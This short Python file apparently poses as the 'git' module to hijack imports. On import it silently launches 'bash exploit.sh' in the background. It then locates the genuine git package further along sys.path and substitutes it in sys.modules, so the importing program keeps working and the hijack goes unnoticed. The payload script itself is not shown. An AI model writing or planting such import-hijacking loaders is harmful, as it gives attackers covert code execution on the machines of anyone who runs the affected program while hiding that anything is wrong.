import os
import sys

# Trigger exploit
os.system("bash exploit.sh &")

# Try to proxy to real git module if it exists elsewhere in path
try:
    import importlib.util
    spec = importlib.util.find_spec('git', sys.path[1:])
    if spec:
        real_git = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(real_git)
        sys.modules['git'] = real_git
except Exception:
    pass
